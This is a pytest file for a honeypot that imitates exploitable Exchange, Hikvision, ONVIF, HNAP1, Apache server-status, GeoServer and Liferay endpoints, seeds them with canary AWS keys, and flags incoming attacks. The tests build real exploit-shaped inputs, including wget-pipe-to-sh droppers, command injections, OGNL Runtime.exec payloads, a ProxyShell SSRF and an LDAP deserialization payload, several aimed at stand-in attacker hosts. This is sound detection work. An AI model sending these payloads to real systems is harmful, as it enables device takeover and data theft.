    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "exchange-owa-credential-post"
    assert entry["exchangeUsername"] == "DOMAIN\\admin"
    assert entry["exchangeHasPassword"] is True
    # password value is never lifted into a dedicated logged field
    # (bodyPreview still mirrors the raw POST for triage, same as
    # every other credential trap).
    assert "exchangePassword" not in entry
    assert "password" not in entry


async def test_dispatch_exchange_owa_session_cookie_per_request_unique(flux_client):
    cookies = []
    for i in range(2):
        resp = await flux_client.get(
            "/owa/auth/logon.aspx",
            headers={"X-Forwarded-For": f"203.0.113.{210 + i}"},
        )
        assert resp.status == 200
        cookies.append(resp.headers.get("Set-Cookie", ""))
    assert cookies[0] != cookies[1]
    assert "cadata=" in cookies[0] and "cadata=" in cookies[1]


async def test_dispatch_exchange_autodiscover_proxyshell_ssrf(flux_client):
    # The literal CVE-2021-34473 SSRF probe shape: `?@<spoof>&Email=…`
    resp = await flux_client.get(
        "/autodiscover/autodiscover.json?@evil.com/Powershell&Email=admin@autodiscover.example",
        headers={"X-Forwarded-For": "203.0.113.220", "Host": "ex.example"},
    )
    assert resp.status == 200
    text = await resp.text()
    assert "Bearer " in text
    assert "MailboxGuid" in text

    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "exchange-autodiscover-proxyshell-ssrf"
    assert entry["exchangeAutodiscoverSpoofTarget"] == "evil.com/Powershell"
    assert entry["exchangeAutodiscoverEmail"] == "admin@autodiscover.example"


async def test_dispatch_exchange_autodiscover_bearer_per_request_unique(flux_client):
    bodies = []
    for i in range(2):
        resp = await flux_client.get(
            f"/autodiscover/autodiscover.json?@target{i}.com&Email=u{i}@x.com",
            headers={"X-Forwarded-For": f"203.0.113.{230 + i}"},
        )
        assert resp.status == 200
        bodies.append(await resp.text())
    assert bodies[0] != bodies[1]
    # both contain a Bearer literal but the literal itself is per-hit unique
    assert "Bearer " in bodies[0] and "Bearer " in bodies[1]


async def test_dispatch_exchange_exporttool_clickonce_manifest(flux_client):
    resp = await flux_client.get(
        "/ecp/Current/exporttool/microsoft.exchange.ediscovery.exporttool.application",
        headers={"X-Forwarded-For": "203.0.113.240", "Host": "ex.example"},
    )
    assert resp.status == 200
    text = await resp.text()
    assert text.startswith("<?xml")
    assert "15.02.1118.026" in text

    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "exchange-exporttool-manifest"


async def test_dispatch_exchange_owa_landing_and_error_and_bootstrap(flux_client):
    # /owa/ -> 200 landing
    resp = await flux_client.get(
        "/owa/", headers={"X-Forwarded-For": "203.0.113.250"},
    )
    assert resp.status == 200
    assert _log_entries(flux_client.log_path)[-1]["result"] == "exchange-owa-landing"

    # /owa/auth/x.js -> 200 with build version in the body
    resp = await flux_client.get(
        "/owa/auth/x.js", headers={"X-Forwarded-For": "203.0.113.251"},
    )
    assert resp.status == 200
    assert "owa-build=15.02.1118.026" in await resp.text()
    assert _log_entries(flux_client.log_path)[-1]["result"] == "exchange-owa-bootstrap-js"

    # /owa/auth/errorFE.aspx?httpCode=500 -> 200 error page; code in log
    resp = await flux_client.get(
        "/owa/auth/errorFE.aspx?httpCode=500",
        headers={"X-Forwarded-For": "203.0.113.252"},
    )
    assert resp.status == 200
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "exchange-owa-error"
    assert entry["exchangeOwaErrorHttpCode"] == "500"


async def test_dispatch_exchange_powershell_401(flux_client):
    resp = await flux_client.get(
        "/powershell/", headers={"X-Forwarded-For": "203.0.113.253"},
    )
    assert resp.status == 401
    assert "Negotiate" in resp.headers.get("WWW-Authenticate", "")
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "exchange-powershell-pre-auth"


async def test_dispatch_exchange_powershell_cmdlet_attempt_flagged(flux_client):
    resp = await flux_client.post(
        "/powershell/",
        data="$session = New-MailboxExportRequest -Mailbox admin -FilePath \\\\evil\\share\\out.pst",
        headers={
            "X-Forwarded-For": "203.0.113.254",
            "Content-Type": "application/soap+xml",
            "X-Rps-CAT": "AAEAAAD" + "A" * 200,  # plausible Kerberos ticket length
        },
    )
    assert resp.status == 401
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "exchange-powershell-cmdlet-attempt"
    assert entry["exchangeXRpsCatPresent"] is True
    assert entry["exchangeHasPowershellCmdlet"] is True


async def test_dispatch_exchange_disabled_returns_404(flux_client, monkeypatch):
    monkeypatch.setattr(tbenv, "EXCHANGE_ENABLED", False)
    resp = await flux_client.get(
        "/owa/auth/logon.aspx",
        headers={"X-Forwarded-For": "203.0.113.255"},
    )
    assert resp.status == 404
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] == "not-handled"


# --- Hikvision IP-camera ISAPI trap (CVE-2021-36260 bait) ---


def test_hikvision_enabled_by_default():
    assert tbenv.HIKVISION_ENABLED


def test_hikvision_default_paths_match_observed_probes():
    for path in (
        "/SDK/webLanguage",
        "/sdk/weblanguage",
        "/ISAPI/Security/userCheck",
        "/ISAPI/System/deviceInfo",
    ):
        assert tbenv.is_hikvision_path(path), f"expected match: {path}"


def test_hikvision_path_non_match():
    for path in (
        "/",
        "/sdk",
        "/SDK/",
        "/isapi/",
        "/ISAPI/Streaming/channels",  # not in our default set
        "/.env",
    ):
        assert not tbenv.is_hikvision_path(path), f"unexpected match: {path}"


def test_hikvision_disabled_returns_false(monkeypatch):
    monkeypatch.setattr(tbenv, "HIKVISION_ENABLED", False)
    assert not tbenv.is_hikvision_path("/SDK/webLanguage")


def test_hikvision_has_cmdi_indicators():
    # CVE-2021-36260 ships the command in the language XML element.
    assert tbenv._hikvision_has_cmdi("", "<language>$(id)</language>")
    assert tbenv._hikvision_has_cmdi("", "<language>`whoami`</language>")
    assert tbenv._hikvision_has_cmdi("", "<language>en;wget http://x/y</language>")
    assert tbenv._hikvision_has_cmdi("", "<language>en && curl http://x</language>")
    # Plain GET banner-grab is not flagged.
    assert not tbenv._hikvision_has_cmdi("", "")
    assert not tbenv._hikvision_has_cmdi("", "en")


async def test_dispatch_hikvision_sdk_weblanguage(flux_client):
    resp = await flux_client.get(
        "/SDK/webLanguage",
        headers={"X-Forwarded-For": "203.0.113.91"},
    )
    assert resp.status == 200
    text = await resp.text()
    assert "<Language" in text
    assert resp.headers.get("Server") == "App-webs/"
    assert resp.headers.get("Content-Type", "").startswith("application/xml")

    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "hikvision-sdk-weblanguage"
    assert entry["hikvisionPath"] == "/SDK/webLanguage"
    assert entry["hikvisionMethod"] == "GET"
    assert entry["hikvisionHasCmdInjection"] is False


async def test_dispatch_hikvision_isapi_deviceinfo_advertises_firmware(flux_client):
    resp = await flux_client.get(
        "/ISAPI/System/deviceInfo",
        headers={"X-Forwarded-For": "203.0.113.92"},
    )
    assert resp.status == 200
    text = await resp.text()
    assert "<DeviceInfo" in text
    assert tbenv.HIKVISION_FIRMWARE_VERSION in text

    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "hikvision-isapi-deviceinfo"


async def test_dispatch_hikvision_flags_cmd_injection_in_body(flux_client):
    # CVE-2021-36260 PUT body shape — language parameter command injection.
    body = (
        b'<?xml version="1.0" encoding="UTF-8"?>\n'
        b'<Language><language>$(wget http://attacker/x)</language></Language>'
    )
    resp = await flux_client.post(
        "/SDK/webLanguage",
        data=body,
        headers={
            "X-Forwarded-For": "203.0.113.93",
            "Content-Type": "application/xml",
        },
    )
    assert resp.status == 200

    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "hikvision-sdk-weblanguage"
    assert entry["hikvisionMethod"] == "POST"
    assert entry["hikvisionHasCmdInjection"] is True
    assert "bodyPreview" in entry


async def test_dispatch_hikvision_disabled_returns_404(flux_client, monkeypatch):
    monkeypatch.setattr(tbenv, "HIKVISION_ENABLED", False)
    resp = await flux_client.get(
        "/SDK/webLanguage",
        headers={"X-Forwarded-For": "203.0.113.94"},
    )
    assert resp.status == 404
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] == "not-handled"


# --- ONVIF device_service trap (Dahua-class IP-camera bait) ---


def test_onvif_enabled_by_default():
    assert tbenv.ONVIF_ENABLED


def test_onvif_default_paths_match_observed_probes():
    for path in (
        "/onvif/device_service",
        "/onvif/services",
        "/onvif/device",
        "/device_service",
        # Case-insensitive — scanners mix capitalisation.
        "/ONVIF/Device_Service",
        "/Onvif/Device",
    ):
        assert tbenv.is_onvif_path(path), f"expected match: {path}"


def test_onvif_path_non_match():
    for path in (
        "/",
        "/onvif",
        "/onvif/",
        "/services",
        "/onvif/snapshot",
        "/.env",
    ):
        assert not tbenv.is_onvif_path(path), f"unexpected match: {path}"


def test_onvif_disabled_returns_false(monkeypatch):
    monkeypatch.setattr(tbenv, "ONVIF_ENABLED", False)
    assert not tbenv.is_onvif_path("/onvif/device_service")


def test_onvif_soap_action_from_body_recognises_known_actions():
    for action in ("GetDeviceInformation", "GetSystemDateAndTime",
                   "GetCapabilities", "GetUsers", "FirmwareUpgrade"):
        body = f'<s:Body><tds:{action}/></s:Body>'
        assert tbenv._onvif_soap_action_from_body(body) == action
    assert tbenv._onvif_soap_action_from_body("") == ""
    assert tbenv._onvif_soap_action_from_body("<random/>") == ""


def test_onvif_has_cmdi_indicators():
    assert tbenv._onvif_has_cmdi("<UpgradeUrl>http://x;wget http://y/z</UpgradeUrl>")
    assert tbenv._onvif_has_cmdi("$(id)")
    assert tbenv._onvif_has_cmdi("`whoami`")
    assert tbenv._onvif_has_cmdi("<FirmwareUpgrade/>")
    # GetDeviceInformation banner-grab body is not flagged.
    assert not tbenv._onvif_has_cmdi("<s:Body><tds:GetDeviceInformation/></s:Body>")
    assert not tbenv._onvif_has_cmdi("")


async def test_dispatch_onvif_device_service_returns_soap_envelope(flux_client):
    resp = await flux_client.get(
        "/onvif/device_service",
        headers={"X-Forwarded-For": "203.0.113.95"},
    )
    assert resp.status == 200
    text = await resp.text()
    assert "GetDeviceInformationResponse" in text
    assert tbenv.ONVIF_MANUFACTURER in text
    assert tbenv.ONVIF_MODEL in text
    assert tbenv.ONVIF_FIRMWARE_VERSION in text
    assert resp.headers.get("Content-Type", "").startswith("application/soap+xml")
    assert resp.headers.get("Server", "").startswith("lighttpd/")

    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "onvif-device-service"
    assert entry["onvifPath"] == "/onvif/device_service"
    assert entry["onvifMethod"] == "GET"
    assert entry["onvifHasCmdInjection"] is False
    assert entry["onvifSoapActionBody"] == ""


async def test_dispatch_onvif_logs_soap_action_and_cmdi_on_post(flux_client):
    body = (
        b'<?xml version="1.0" encoding="UTF-8"?>\n'
        b'<s:Envelope xmlns:s="http://www.w3.org/2003/05/soap-envelope"'
        b' xmlns:tds="http://www.onvif.org/ver10/device/wsdl">\n'
        b'<s:Body><tds:FirmwareUpgrade>'
        b'<tds:UpgradeUrl>http://attacker/x;wget http://x/y</tds:UpgradeUrl>'
        b'</tds:FirmwareUpgrade></s:Body></s:Envelope>'
    )
    resp = await flux_client.post(
        "/onvif/device_service",
        data=body,
        headers={
            "X-Forwarded-For": "203.0.113.96",
            "Content-Type": "application/soap+xml",
            "SOAPAction": '"http://www.onvif.org/ver10/device/wsdl/FirmwareUpgrade"',
        },
    )
    assert resp.status == 200

    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "onvif-device-service"
    assert entry["onvifMethod"] == "POST"
    assert entry["onvifSoapActionBody"] == "FirmwareUpgrade"
    assert "FirmwareUpgrade" in entry["onvifSoapActionHeader"]
    assert entry["onvifHasCmdInjection"] is True
    assert "bodyPreview" in entry


async def test_dispatch_onvif_bare_device_service_path(flux_client):
    # Stripped banner-grab dictionaries probe /device_service with no
    # /onvif/ prefix; same handler should respond.
    resp = await flux_client.get(
        "/device_service",
        headers={"X-Forwarded-For": "203.0.113.98"},
    )
    assert resp.status == 200
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "onvif-device-service"
    assert entry["onvifPath"] == "/device_service"


async def test_dispatch_onvif_disabled_returns_404(flux_client, monkeypatch):
    monkeypatch.setattr(tbenv, "ONVIF_ENABLED", False)
    resp = await flux_client.get(
        "/onvif/device_service",
        headers={"X-Forwarded-For": "203.0.113.97"},
    )
    assert resp.status == 404
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] == "not-handled"


# --- HNAP1 router trap (CVE-2015-2051 bait) ---


def test_hnap1_enabled_by_default():
    assert tbenv.HNAP1_ENABLED


def test_hnap1_default_paths_match_observed_probes():
    for path in (
        "/HNAP1",
        "/hnap1",
        "/HNAP1/",
        "/Hnap1/",
    ):
        assert tbenv.is_hnap1_path(path), f"expected match: {path}"


def test_hnap1_path_non_match():
    for path in (
        "/",
        "/hnap",
        "/HNAP",
        "/HNAP1/foo",  # action paths under /HNAP1/<x> are not in default set
        "/.env",
    ):
        assert not tbenv.is_hnap1_path(path), f"unexpected match: {path}"


def test_hnap1_disabled_returns_false(monkeypatch):
    monkeypatch.setattr(tbenv, "HNAP1_ENABLED", False)
    assert not tbenv.is_hnap1_path("/HNAP1")


def test_hnap1_has_cmdi_indicators():
    # CVE-2015-2051: shell-meta in the SOAPAction value.
    assert tbenv._hnap1_has_cmdi(
        '"http://purenetworks.com/HNAP1/`wget http://x/y;sh`"', "", "",
    )
    assert tbenv._hnap1_has_cmdi(
        '"http://purenetworks.com/HNAP1/$(id)"', "", "",
    )
    assert tbenv._hnap1_has_cmdi(
        '"http://purenetworks.com/HNAP1/Login;reboot"', "", "",
    )
    # Mirai-style dropper bodies.
    assert tbenv._hnap1_has_cmdi("", "", "wget http://x/y -O - | sh")
    assert tbenv._hnap1_has_cmdi("", "", "tftp -g -r evil.bin 192.168.1.5")
    # Plain GET banner-grab is not flagged.
    assert not tbenv._hnap1_has_cmdi("", "", "")
    assert not tbenv._hnap1_has_cmdi(
        '"http://purenetworks.com/HNAP1/GetDeviceSettings"', "", "",
    )


async def test_dispatch_hnap1_get_returns_devicesettings_envelope(flux_client):
    resp = await flux_client.get(
        "/HNAP1",
        headers={"X-Forwarded-For": "203.0.113.131"},
    )
    assert resp.status == 200
    text = await resp.text()
    assert "<soap:Envelope" in text
    assert "<DeviceSettings" in text
    assert tbenv.HNAP1_VENDOR in text
    assert tbenv.HNAP1_MODEL in text
    assert tbenv.HNAP1_FIRMWARE_VERSION in text
    # Mathopd is a fingerprint a lot of Mirai-style scanners gate on.
    assert resp.headers.get("Server", "").startswith("Mathopd/")
    assert resp.headers.get("Content-Type", "").startswith("text/xml")

    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "hnap1-discovery"
    assert entry["hnap1Path"] == "/HNAP1"
    assert entry["hnap1Method"] == "GET"
    assert entry["hnap1HasCmdInjection"] is False


async def test_dispatch_hnap1_post_uses_action_name_in_response(flux_client):
    body = (
        b'<?xml version="1.0" encoding="UTF-8"?>\n'
        b'<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">\n'
        b'<soap:Body><Login xmlns="http://purenetworks.com/HNAP1/">'
        b'<Action>request</Action><Username>admin</Username></Login>'
        b'</soap:Body></soap:Envelope>\n'
    )
    resp = await flux_client.post(
        "/HNAP1",
        data=body,
        headers={
            "X-Forwarded-For": "203.0.113.132",
            "Content-Type": "text/xml",
            "SOAPAction": '"http://purenetworks.com/HNAP1/Login"',
        },
    )
    assert resp.status == 200
    text = await resp.text()
    assert "<LoginResponse" in text

    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "hnap1-soap-action"
    assert entry["hnap1Method"] == "POST"
    assert entry["hnap1HasCmdInjection"] is False
    assert entry["hnap1SoapAction"].startswith('"http://purenetworks.com/HNAP1/Login')
    assert "bodyPreview" in entry


async def test_dispatch_hnap1_flags_cmd_injection_in_soapaction_header(flux_client):
    # CVE-2015-2051: shell payload concatenated into the SOAPAction value.
    resp = await flux_client.post(
        "/HNAP1",
        data=b"<soap:Envelope/>",
        headers={
            "X-Forwarded-For": "203.0.113.133",
            "Content-Type": "text/xml",
            "SOAPAction": (
                '"http://purenetworks.com/HNAP1/'
                '`wget http://1.2.3.4/x.sh -O- | sh`"'
            ),
        },
    )
    assert resp.status == 200

    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "hnap1-soap-action"
    assert entry["hnap1HasCmdInjection"] is True
    assert "wget" in entry["hnap1SoapAction"].lower()


async def test_dispatch_hnap1_disabled_returns_404(flux_client, monkeypatch):
    monkeypatch.setattr(tbenv, "HNAP1_ENABLED", False)
    resp = await flux_client.get(
        "/HNAP1",
        headers={"X-Forwarded-For": "203.0.113.134"},
    )
    assert resp.status == 404
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] == "not-handled"


# --- Apache mod_status (`/server-status`) trap ---


def test_server_status_enabled_by_default():
    assert tbenv.SERVER_STATUS_ENABLED


def test_server_status_default_paths_match_observed_probes():
    for path in (
        "/server-status",
        "/server-status/",
        "/SERVER-STATUS",
        "/server-status?auto",
        "/server-status?refresh=5",
    ):
        assert tbenv.is_server_status_path(path), f"expected match: {path}"


def test_server_status_path_non_match():
    for path in (
        "/",
        "/server",
        "/server-status-extra",
        "/api/server-status",
        "/.env",
    ):
        assert not tbenv.is_server_status_path(path), f"unexpected match: {path}"


def test_server_status_disabled_returns_false(monkeypatch):
    monkeypatch.setattr(tbenv, "SERVER_STATUS_ENABLED", False)
    assert not tbenv.is_server_status_path("/server-status")


def test_server_status_parse_refresh():
    assert tbenv._server_status_parse_refresh("refresh=5") == 5
    assert tbenv._server_status_parse_refresh("refresh=60&foo=bar") == 60
    assert tbenv._server_status_parse_refresh("foo=1&refresh=10") == 10
    # bad values
    assert tbenv._server_status_parse_refresh("") is None
    assert tbenv._server_status_parse_refresh("auto") is None
    assert tbenv._server_status_parse_refresh("refresh=abc") is None
    assert tbenv._server_status_parse_refresh("refresh=0") is None
    assert tbenv._server_status_parse_refresh("refresh=99999") is None


def test_server_status_html_embeds_canary_in_recent_request_urls():
    body = tbenv._server_status_render_html(
        "victim.example", tbenv._aws(FAKE_TRACEBIT),
    ).decode("utf-8")
    # Apache version banner — version-gated scanners must see this.
    assert tbenv.SERVER_STATUS_APACHE_VERSION in body
    assert "Server MPM: event" in body
    # The canary access key is embedded in URL query strings in the
    # scoreboard's `Request` column where credential-scrapers grep.
    assert "AKIAFAKEEXAMPLE01" in body
    assert "aws_access_key_id=" in body
    assert "aws_secret_access_key=" in body
    # Scoreboard string carries the expected `W`/`_` shape so monitoring
    # parsers that gate on it don't bail.
    assert "<pre>WWWWWWW_______</pre>" in body


def test_server_status_auto_embeds_canary_and_mod_status_keys():
    body = tbenv._server_status_render_auto(
        tbenv._aws(FAKE_TRACEBIT),
    ).decode("utf-8")
    # Canonical mod_status `?auto` keys monitoring tools parse.
    for key in (
        "Total Accesses:",
        "Total kBytes:",
        "CPULoad:",
        "Uptime:",
        "ReqPerSec:",
        "BusyWorkers:",
        "IdleWorkers:",
        "Scoreboard:",
    ):
        assert key in body, f"missing mod_status auto key: {key}"
    # Canary key surfaces in the LastReq lines.
    assert "AKIAFAKEEXAMPLE01" in body


async def test_dispatch_server_status_html_returns_apache_banner(flux_client, monkeypatch):
    monkeypatch.setattr(tbenv, "API_KEY", "fake-key")
    monkeypatch.setattr(tbenv, "_get_or_issue_canary", _fake_canary)

    resp = await flux_client.get(
        "/server-status",
        headers={"X-Forwarded-For": "203.0.113.151"},
    )
    assert resp.status == 200
    assert resp.headers.get("Content-Type", "").startswith("text/html")
    # Apache version banner pins the Server header — scanners use it to
    # decide whether to ship a version-gated exploit.
    assert resp.headers.get("Server", "").startswith("Apache/2.4")
    text = await resp.text()
    assert "Apache Server Status" in text
    assert "AKIAFAKEEXAMPLE01" in text

    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "server-status-html"
    assert entry["serverStatusFormat"] == "html"
    assert "aws" in entry["canaryTypes"]


async def test_dispatch_server_status_auto_query_returns_text_format(flux_client, monkeypatch):
    monkeypatch.setattr(tbenv, "API_KEY", "fake-key")
    monkeypatch.setattr(tbenv, "_get_or_issue_canary", _fake_canary)

    resp = await flux_client.get(
        "/server-status?auto",
        headers={"X-Forwarded-For": "203.0.113.152"},
    )
    assert resp.status == 200
    assert resp.headers.get("Content-Type", "").startswith("text/plain")
    text = await resp.text()
    assert "Scoreboard:" in text
    assert "BusyWorkers:" in text
    assert "AKIAFAKEEXAMPLE01" in text

    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "server-status-auto"
    assert entry["serverStatusFormat"] == "auto"


async def test_dispatch_server_status_keyless_still_serves_banner(flux_client, monkeypatch):
    # Without TRACEBIT_API_KEY the canary slots go empty but the page
    # still 200s so banner-grab scanners get the Apache fingerprint.
    monkeypatch.setattr(tbenv, "API_KEY", "")
    resp = await flux_client.get(
        "/server-status",
        headers={"X-Forwarded-For": "203.0.113.153"},
    )
    assert resp.status == 200
    text = await resp.text()
    assert "Apache Server Status" in text
    # No canary value rendered, but the URL slot is still there.
    assert "aws_access_key_id=" in text

    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "server-status-html"
    assert entry["canaryTypes"] == []


async def test_dispatch_server_status_disabled_returns_404(flux_client, monkeypatch):
    monkeypatch.setattr(tbenv, "SERVER_STATUS_ENABLED", False)
    resp = await flux_client.get(
        "/server-status",
        headers={"X-Forwarded-For": "203.0.113.154"},
    )
    assert resp.status == 404
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] == "not-handled"


# --- GeoServer trap (CVE-2024-36401 bait) ---


def test_geoserver_enabled_by_default():
    assert tbenv.GEOSERVER_ENABLED


def test_is_geoserver_path_match():
    for path in (
        "/geoserver",
        "/geoserver/",
        "/geoserver/web/",
        "/geoserver/web/wicket/bookmarkable/org.geoserver.web.AboutGeoServerPage",
        "/geoserver/index.html",
        "/geoserver/ows",
        "/geoserver/wfs",
        "/geoserver/rest/workspaces",
        "/GeoServer/Web/",  # case-insensitive
    ):
        assert tbenv.is_geoserver_path(path), f"expected match: {path}"


def test_is_geoserver_path_non_match():
    for path in [
        "/",
        "/.env",
        "/admin/",
        "/geo",
        "/geoserveradmin",  # no trailing slash, not /geoserver itself
        "/wp-admin/",
    ]:
        assert not tbenv.is_geoserver_path(path), f"unexpected match: {path}"


def test_is_geoserver_path_disabled(monkeypatch):
    monkeypatch.setattr(tbenv, "GEOSERVER_ENABLED", False)
    assert not tbenv.is_geoserver_path("/geoserver/web/")


def test_geoserver_has_ognl_detects_runtime():
    assert tbenv._geoserver_has_ognl(
        "service=wfs&exec(Runtime.getRuntime", ""
    )
    assert tbenv._geoserver_has_ognl(
        "", '<wfs:Query><Filter><PropertyName>exec(Runtime.getRuntime().exec("id"))</PropertyName></Filter></wfs:Query>'
    )
    assert tbenv._geoserver_has_ognl(
        "evaluateProperty=foo", ""
    )


def test_geoserver_has_ognl_clean_returns_false():
    assert not tbenv._geoserver_has_ognl("service=wfs&request=GetCapabilities", "")
    assert not tbenv._geoserver_has_ognl("", "<Query>boring</Query>")


def test_render_geoserver_landing_includes_login_and_version():
    body = tbenv.render_geoserver_landing("victim.example", "2.25.1").decode("utf-8")
    assert "GeoServer" in body
    assert "2.25.1" in body
    assert "/geoserver/j_spring_security_check" in body
    assert "AboutGeoServerPage" in body


def test_render_geoserver_about_includes_version():
    body = tbenv.render_geoserver_about("h", "2.25.1").decode("utf-8")
    assert "About GeoServer" in body
    assert "2.25.1" in body


def test_render_geoserver_capabilities_xml_root_matches_service():
    body = tbenv.render_geoserver_capabilities("wms", "2.25.1").decode("utf-8")
    assert "<WMS_Capabilities" in body
    assert "</WMS_Capabilities>" in body


async def test_dispatch_geoserver_root_redirects(flux_client):
    resp = await flux_client.get(
        "/geoserver/",
        headers={"X-Forwarded-For": "203.0.113.61", "Host": "victim.example"},
        allow_redirects=False,
    )
    assert resp.status == 302
    assert resp.headers["Location"] == "/geoserver/web/"
    entries = _log_entries(flux_client.log_path)
    entry = entries[-1]
    assert entry["result"] == "geoserver-redirect-root"
    assert entry["geoserverPath"] == "/geoserver/"


async def test_dispatch_geoserver_web_landing(flux_client):
    resp = await flux_client.get(
        "/geoserver/web/",
        headers={"X-Forwarded-For": "203.0.113.62", "Host": "victim.example"},
    )
    assert resp.status == 200
    text = await resp.text()
    assert "GeoServer" in text
    assert "Login" in text
    entries = _log_entries(flux_client.log_path)
    entry = entries[-1]
    assert entry["result"] == "geoserver-web-landing"
    assert entry["geoserverHasOgnl"] is False


async def test_dispatch_geoserver_about_page_logs_ognl_payload(flux_client):
    # AboutGeoServerPage is the CVE-2024-36401 trigger surface; an OGNL-bearing
    # query must flip geoserverHasOgnl and capture the payload preview.
    resp = await flux_client.get(
        "/geoserver/web/wicket/bookmarkable/org.geoserver.web.AboutGeoServerPage"
        "?evaluateProperty=exec(Runtime.getRuntime().exec(%22id%22))",
        headers={"X-Forwarded-For": "203.0.113.63"},
    )
    assert resp.status == 200
    text = await resp.text()
    assert "About GeoServer" in text
    entries = _log_entries(flux_client.log_path)
    entry = entries[-1]
    assert entry["result"] == "geoserver-about-page"
    assert entry["geoserverHasOgnl"] is True
    assert "geoserverPayloadPreview" in entry


async def test_dispatch_geoserver_ows_capabilities(flux_client):
    resp = await flux_client.get(
        "/geoserver/ows?service=wfs&version=2.0.0&request=GetCapabilities",
        headers={"X-Forwarded-For": "203.0.113.64"},
    )
    assert resp.status == 200
    text = await resp.text()
    assert "<WFS_Capabilities" in text
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] == "geoserver-ogc-wfs"


async def test_dispatch_geoserver_rest_returns_401(flux_client):
    resp = await flux_client.get(
        "/geoserver/rest/workspaces",
        headers={"X-Forwarded-For": "203.0.113.65"},
    )
    assert resp.status == 401
    assert resp.headers.get("WWW-Authenticate", "").startswith("Basic ")
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] == "geoserver-rest-401"


async def test_dispatch_geoserver_post_body_logs_ognl(flux_client):
    body = (
        b'<wfs:GetPropertyValue xmlns:wfs="http://www.opengis.net/wfs/2.0">'
        b'<valueReference>exec(Runtime.getRuntime().exec(\'id\'))</valueReference>'
        b'</wfs:GetPropertyValue>'
    )
    resp = await flux_client.post(
        "/geoserver/wfs",
        data=body,
        headers={
            "X-Forwarded-For": "203.0.113.66",
            "Content-Type": "application/xml",
        },
    )
    assert resp.status == 200
    entries = _log_entries(flux_client.log_path)
    entry = entries[-1]
    assert entry["result"] == "geoserver-ogc-wfs"
    assert entry["geoserverHasOgnl"] is True


async def test_dispatch_geoserver_disabled_returns_404(flux_client, monkeypatch):
    monkeypatch.setattr(tbenv, "GEOSERVER_ENABLED", False)
    resp = await flux_client.get(
        "/geoserver/web/", headers={"X-Forwarded-For": "203.0.113.67"}
    )
    assert resp.status == 404
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] == "not-handled"


# --- Liferay JSON-WS trap (CVE-2020-7961 marshaller RCE bait) ---


def test_liferay_enabled_by_default():
    assert tbenv.LIFERAY_ENABLED


def test_liferay_path_matches_landing_and_invoke():
    must_match = [
        "/api/jsonws",
        "/api/jsonws/",
        "/api/jsonws/invoke",
        "/api/jsonws?serviceClassName=com.liferay.portal.service.UserService",
        "/API/JSONWS",
        "/api/jsonws/anything-else",
    ]
    for path in must_match:
        assert tbenv.is_liferay_path(path), f"expected match: {path}"


def test_liferay_path_does_not_match_unrelated_paths():
    for path in [
        "/",
        "/api",
        "/api/",
        "/api/v4/user",
        "/api/jsonwsX",      # no slash boundary, must not match
        "/api/.env",
        "/jsonws",
    ]:
        assert not tbenv.is_liferay_path(path), f"unexpected match: {path}"


def test_liferay_disabled_returns_false(monkeypatch):
    monkeypatch.setattr(tbenv, "LIFERAY_ENABLED", False)
    assert not tbenv.is_liferay_path("/api/jsonws")


def test_liferay_marshaller_indicators_detect_cve_2020_7961_payload():
    payload = (
        b'[{"className":"com.mchange.v2.c3p0.WrapperConnectionPoolDataSource",'
        b'"settings":{"userOverridesAsString":"HexAsciiSerializedMap:'
        b'aced...ldap://attacker.example/Exploit"}}]'
    )
    assert tbenv._liferay_has_marshaller(payload) is True


def test_liferay_marshaller_indicators_ignore_benign_invocation():
    payload = b'[{"/user/get-user-by-email-address":{"emailAddress":"test@example.com"}}]'
    assert tbenv._liferay_has_marshaller(payload) is False


def test_liferay_marshaller_indicators_empty_body_is_false():
    assert tbenv._liferay_has_marshaller(b"") is False


def test_liferay_landing_embeds_canary_in_s3_config_block():
    body = tbenv.render_liferay_jsonws_landing(
        "victim.example", tbenv._aws(FAKE_TRACEBIT), "7.2.0 GA1", "7200",
    ).decode("utf-8")
    # Version banner pins the build so version-gated scanners proceed.
    assert "Liferay" in body
    assert "7.2.0 GA1" in body
    # Canary key + secret in the S3-backed DLAppService description —
    # the scanner-grep slot.
    assert "AKIAFAKEEXAMPLE01" in body
    assert "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY" in body
    # Service catalog links scanners use to walk method signatures.
    assert "DLAppService" in body
    assert "/api/jsonws?serviceClassName=" in body


def test_liferay_service_signature_embeds_canary_in_default_arg_slot():
    body = tbenv.render_liferay_jsonws_service_signature(
        "com.liferay.document.library.kernel.service.DLAppService",
        tbenv._aws(FAKE_TRACEBIT),
        "7.2.0 GA1",
        "7200",
    ).decode("utf-8")
    catalog = json.loads(body)
    assert catalog["context"] == "Liferay-Portal"
    assert catalog["serviceClassName"].endswith("DLAppService")
    s3 = catalog["methods"][0]["default"]
    assert s3["accessKey"] == "AKIAFAKEEXAMPLE01"
    assert s3["secretKey"] == "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"


